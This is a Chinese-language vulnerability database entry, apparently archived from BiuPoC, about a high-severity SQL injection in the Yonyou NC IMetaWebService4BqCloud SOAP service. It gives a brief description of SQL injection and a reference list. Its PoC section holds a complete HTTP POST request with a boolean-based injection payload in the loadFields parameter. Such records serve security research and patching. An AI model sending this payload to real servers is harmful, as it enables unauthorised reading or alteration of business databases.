---
title: 用友NC IMetaWebService4BqCloud SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友NC
published: '2025-07-15 12:01:37'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/d564051c-f07e-41c9-82ce-afe56efc6c3d
biupoc_url: https://poc.biu.life/ti/ozkA5eQEAcotHeGKd-InV8sA6MarCrhirWRIRjJpdOuJFsVb096CxVQsoSwkPkGxmFjHhgyZN7zG0ebFAPnjNa8fizcZWI_DTQ
references:
- https://www.aqtd.com/nd.jsp?id=5232
- https://www.ddpoc.com/DVB-2025-8703.html
- https://www.cnblogs.com/0day-li/p/19007070
- https://cn-sec.com/archives/2161525.html
- https://github.com/novysodope/fupo_for_yonyou
- https://cn-sec.com/archives/4839100.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# 用友NC IMetaWebService4BqCloud SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ozkA5eQEAcotHeGKd-InV8sA6MarCrhirWRIRjJpdOuJFsVb096CxVQsoSwkPkGxmFjHhgyZN7zG0ebFAPnjNa8fizcZWI_DTQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友NC
- **收录日期**：2025-07-15 12:01:37
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /uapws/service/uap.pubitf.ae.meta.IMetaWebService4BqCloud HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Length: 310
Content-Type: text/xml
Soapaction: urn:loadFields
User-Agent: Mozilla/5.0 (ZZ; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:imet="http://meta.ae.pubitf.uap/IMetaWebService4BqCloud"><soapenv:Header/><soapenv:Body><imet:loadFields><!--Optional:--><imet:string>SmartModel^2'+or+1%3d%3d1+--</imet:string></imet:loadFields></soapenv:Body></soapenv:Envelope>
```

独立文件：[`pocs/2025/2025_用友nc-imetawebservice4bqcloud-sql注入漏洞.http`](../../pocs/2025/2025_用友nc-imetawebservice4bqcloud-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/d564051c-f07e-41c9-82ce-afe56efc6c3d
- https://www.aqtd.com/nd.jsp?id=5232
- https://www.ddpoc.com/DVB-2025-8703.html
- https://www.cnblogs.com/0day-li/p/19007070
- https://cn-sec.com/archives/2161525.html
- https://github.com/novysodope/fupo_for_yonyou
- https://cn-sec.com/archives/4839100.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
